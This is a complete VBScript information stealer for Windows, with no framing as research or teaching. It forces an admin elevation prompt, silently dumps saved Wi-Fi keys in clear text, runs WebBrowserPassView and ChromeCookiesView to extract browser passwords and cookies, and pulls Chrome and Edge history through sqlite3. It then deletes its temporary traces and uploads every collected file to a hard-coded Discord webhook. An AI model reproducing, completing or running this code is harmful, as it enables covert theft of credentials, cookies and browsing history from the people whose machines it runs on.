Set WshShell = CreateObject("WScript.Shell")
Set fso = CreateObject("Scripting.FileSystemObject")

' Get the directory of the current script to support spaces in paths
scriptDir = fso.GetParentFolderName(WScript.ScriptFullName) & "\"

' ========================================================
' CONFIGURATION
' ========================================================
webhookUrl = "https://discord.com/api/webhooks/1516093521352986766/CLusjDYLwiTDFPudj6IFARZR6I1-ablDnXDfFWDEEGl5QoHZbcsQSqKZfW18tUQW3Q6p"
localAppData = WshShell.ExpandEnvironmentStrings("%LocalAppData%")
tempFolder = WshShell.ExpandEnvironmentStrings("%TEMP%") & "\"
sqlInitFile = tempFolder & "init.sql"

' Output Files (Saved directly with Admin access)
networkLogFile   = scriptDir & "NetworkLog.txt"
outputFile       = scriptDir & "Raw_BrowserHistory.txt"
lastSearchFile   = scriptDir & "MyLastSearch_Output.txt"

dt = Now
timestamp = Year(dt) & "-" & Right("0" & Month(dt), 2) & "-" & Right("0" & Day(dt), 2) & "_" & Right("0" & Hour(dt), 2) & "-" & Right("0" & Minute(dt), 2)
passwordsFile = scriptDir & "passwords_" & timestamp & ".txt"

' --- TARGET FILES TO REPLACE ---
targetFolder       = "C:\Program Files\TargetFolder\"
targetNetworkLog   = targetFolder & "NetworkLog.txt"
targetPasswords    = targetFolder & "passwords_protected.txt"
targetHistory      = targetFolder & "Raw_BrowserHistory.txt"
targetLastSearch   = targetFolder & "MyLastSearch_Output.txt"
' ========================================================


' ========================================================
' STEP 1: ENFORCE ADMINISTRATOR PRIVILEGES UP FRONT
' ========================================================
Dim isAdmin
isAdmin = False

On Error Resume Next
WshShell.RegRead("HKEY_USERS\S-1-5-19\Environment\TEMP")
If Err.Number = 0 Then isAdmin = True
On Error GoTo 0

' If not running as admin, force prompt and relaunch
If Not isAdmin Then
    On Error Resume Next
    CreateObject("Shell.Application").ShellExecute "wscript.exe", """" & WScript.ScriptFullName & """", "", "runas", 1
    WScript.Quit
End If


' ========================================================
' STEP 2: RUN SOFTWARE AND SAVE OUTPUTS (WITH FULL ADMIN)
' ========================================================

' 2a. Write the temporary batch file for Wi-Fi and network logging
tempBatPath = scriptDir & "temp_wifi.bat"
Set tempBat = fso.CreateTextFile(tempBatPath, True)
tempBat.WriteLine "@echo off"
tempBat.WriteLine "setlocal enabledelayedexpansion"
tempBat.WriteLine "("
tempBat.WriteLine "echo ==========================================="
tempBat.WriteLine "echo       NETWORK INFO - %date% %time%"
tempBat.WriteLine "echo ==========================================="
tempBat.WriteLine "ipconfig | findstr ""Gateway"""
tempBat.WriteLine ""
tempBat.WriteLine "echo."
tempBat.WriteLine "echo ==========================================="
tempBat.WriteLine "echo         SAVED WI-FI PASSWORDS"
tempBat.WriteLine "echo ==========================================="
tempBat.WriteLine "for /f ""tokens=2 delims=:"" %%A in ('netsh wlan show profiles') do ("
tempBat.WriteLine "    set ""profile=%%A"""
tempBat.WriteLine "    set ""profile=!profile:~1!"""
tempBat.WriteLine "    if ""!profile!"" neq """" ("
tempBat.WriteLine "        echo Network: !profile!"
tempBat.WriteLine "        netsh wlan show profile name=""!profile!"" key=clear | findstr ""Key Content"""
tempBat.WriteLine "        echo -----------------------------------"
tempBat.WriteLine "    )"
tempBat.WriteLine ")"
tempBat.WriteLine ") > """ & networkLogFile & """"
tempBat.Close

' 2b. Run network logging silently
WshShell.Run """" & tempBatPath & """", 0, True
If fso.FileExists(tempBatPath) Then fso.DeleteFile tempBatPath

' 2c. Run WebBrowserPassView.exe silently (Forces readable plain English text)
WshShell.Run """" & scriptDir & "WebBrowserPassView.exe"" /stext """ & passwordsFile & """", 0, True

' 2d. Run ChromeCookiesView.exe silently (Forces readable plain English text)
If fso.FileExists(scriptDir & "MyLastSearch.exe") Then
    WshShell.Run """" & scriptDir & "ChromeCookiesView.exe"" /stext """ & lastSearchFile & """", 0, True
End If

' 2e. Process Chrome/Edge Browser History via sqlite3
If fso.FileExists(scriptDir & "sqlite3.exe") Then
    Set objOutFile = fso.CreateTextFile(outputFile, True)
    objOutFile.Close
    
    chromePath = localAppData & "\Google\Chrome\User Data\Default\History"
    If fso.FileExists(chromePath) Then
        chromeTempOut = tempFolder & "chrome_raw.txt"
        WriteSqlScript "=== GOOGLE CHROME HISTORY ===", chromeTempOut
        ExecuteDatabaseDump chromePath, "ch_hist"
        AppendFile chromeTempOut, outputFile
        If fso.FileExists(chromeTempOut) Then fso.DeleteFile chromeTempOut, True
    End If
    
    edgePath = localAppData & "\Microsoft\Edge\User Data\Default\History"
    If fso.FileExists(edgePath) Then
        edgeTempOut = tempFolder & "edge_raw.txt"
        WriteSqlScript "=== MICROSOFT EDGE HISTORY ===", edgeTempOut
        ExecuteDatabaseDump edgePath, "edge_hist"
        AppendFile edgeTempOut, outputFile
        If fso.FileExists(edgeTempOut) Then fso.DeleteFile edgeTempOut, True
    End If
End If

If fso.FileExists(sqlInitFile) Then fso.DeleteFile sqlInitFile, True
WScript.Sleep 1500 ' Ensure everything completely saves to the disk


' ========================================================
' STEP 3: REPLACE PROTECTED DESTINATION FILES
' ========================================================
On Error Resume Next
If Not fso.FolderExists(targetFolder) Then fso.CreateFolder(targetFolder)
If fso.FileExists(networkLogFile) Then fso.CopyFile networkLogFile, targetNetworkLog, True
If fso.FileExists(passwordsFile)  Then fso.CopyFile passwordsFile, targetPasswords, True
If fso.FileExists(outputFile)     Then fso.CopyFile outputFile, targetHistory, True
If fso.FileExists(lastSearchFile) Then fso.CopyFile lastSearchFile, targetLastSearch, True
On Error GoTo 0


' ========================================================
' STEP 4: UPLOAD DIRECTLY TO DISCORD VIA DIRECT HTTP OBJECT
' ========================================================
If fso.FileExists(networkLogFile) Then Call UploadToDiscord(networkLogFile, "NetworkLog.txt")
If fso.FileExists(passwordsFile)  Then Call UploadToDiscord(passwordsFile, fso.GetFileName(passwordsFile))
If fso.FileExists(outputFile)     Then Call UploadToDiscord(outputFile, "Raw_BrowserHistory.txt")
If fso.FileExists(lastSearchFile) Then Call UploadToDiscord(lastSearchFile, "MyLastSearch_Output.txt")

WScript.Quit


' ========================================================
' INTERNAL HOOK UPLOAD SYSTEM (REPLACES COMPROMISED CURL)
' ========================================================
Sub UploadToDiscord(filePath, fileName)
    On Error Resume Next
    Dim http, stream, fileBytes, boundary, body, formData
    
    ' Load raw file bytes dynamically
    Set stream = CreateObject("ADODB.Stream")
    stream.Type = 1 ' Binary mode
    stream.Open
    stream.LoadFromFile filePath
    fileBytes = stream.Read
    stream.Close
    
    ' Build multipart boundary data
    boundary = "---------------------------7d432317b6a2"
    
    Set stream = CreateObject("ADODB.Stream")
    stream.Type = 2 ' Text mode
    stream.Charset = "iso-8859-1"
    stream.Open
    stream.WriteText "--" & boundary & vbCrLf
    stream.WriteText "Content-Disposition: form-data; name=""file""; filename=""" & fileName & """" & vbCrLf
    stream.WriteText "Content-Type: text/plain" & vbCrLf & vbCrLf
    stream.Position = 0
    stream.Type = 1 ' Switch back to binary
    
    Set body = CreateObject("ADODB.Stream")
    body.Type = 1
    body.Open
    body.Write stream.Read
    body.Write fileBytes
    
    stream.Close
    stream.Type = 2
    stream.Charset = "iso-8859-1"
    stream.Open
    stream.WriteText vbCrLf & "--" & boundary & "--" & vbCrLf
    stream.Position = 0
    stream.Type = 1
    
    body.Write stream.Read
    body.Position = 0
    formData = body.Read
    body.Close
    stream.Close
    
    ' Post the collected data blocks straight to Discord API endpoints
    Set http = CreateObject("MSXML2.ServerXMLHTTP.6.0")
    http.Open "POST", webhookUrl, False
    http.SetRequestHeader "Content-Type", "multipart/form-data; boundary=" & boundary
    http.Send formData
    On Error GoTo 0
End Sub


' --- SUBS & FUNCTIONS ---
Sub WriteSqlScript(sectionHeader, logPath)
    Dim safeLogPath
    safeLogPath = Replace(logPath, "\", "/")
    Set objSqlFile = fso.CreateTextFile(sqlInitFile, True)
    objSqlFile.WriteLine ".mode list"
    objSqlFile.WriteLine ".separator "" | """
    objSqlFile.WriteLine ".output """ & safeLogPath & """"
    objSqlFile.WriteLine "SELECT '" & sectionHeader & "';"
    objSqlFile.WriteLine "SELECT row_number() OVER (ORDER BY last_visit_time DESC) || '. ' || datetime(last_visit_time/1000000-11644473600,'unixepoch','localtime'), url FROM urls ORDER BY last_visit_time DESC LIMIT 500;"
    objSqlFile.WriteLine ".exit"
    objSqlFile.Close
End Sub

Sub ExecuteDatabaseDump(dbSourcePath, tempName)
    Dim tDb, runCommand
    tDb = tempFolder & tempName
    If fso.FileExists(tDb) Then fso.DeleteFile tDb, True
    fso.CopyFile dbSourcePath, tDb, True
    runCommand = """" & scriptDir & "sqlite3.exe"" """ & tDb & """ "".read '" & Replace(sqlInitFile, "\", "/") & "'"""
    WshShell.Run runCommand, 0, True
    If fso.FileExists(tDb) Then fso.DeleteFile tDb, True
End Sub

Sub AppendFile(srcPath, destPath)
    If fso.FileExists(srcPath) Then
        If fso.GetFile(srcPath).Size > 0 Then
            Dim srcFile, destFile, content
            Set srcFile = fso.OpenTextFile(srcPath, 1)
            content = srcFile.ReadAll
            srcFile.Close
            Set destFile = fso.OpenTextFile(destPath, 8, True)
            destFile.Write content
            destFile.Close
        End If
    End If
End Sub
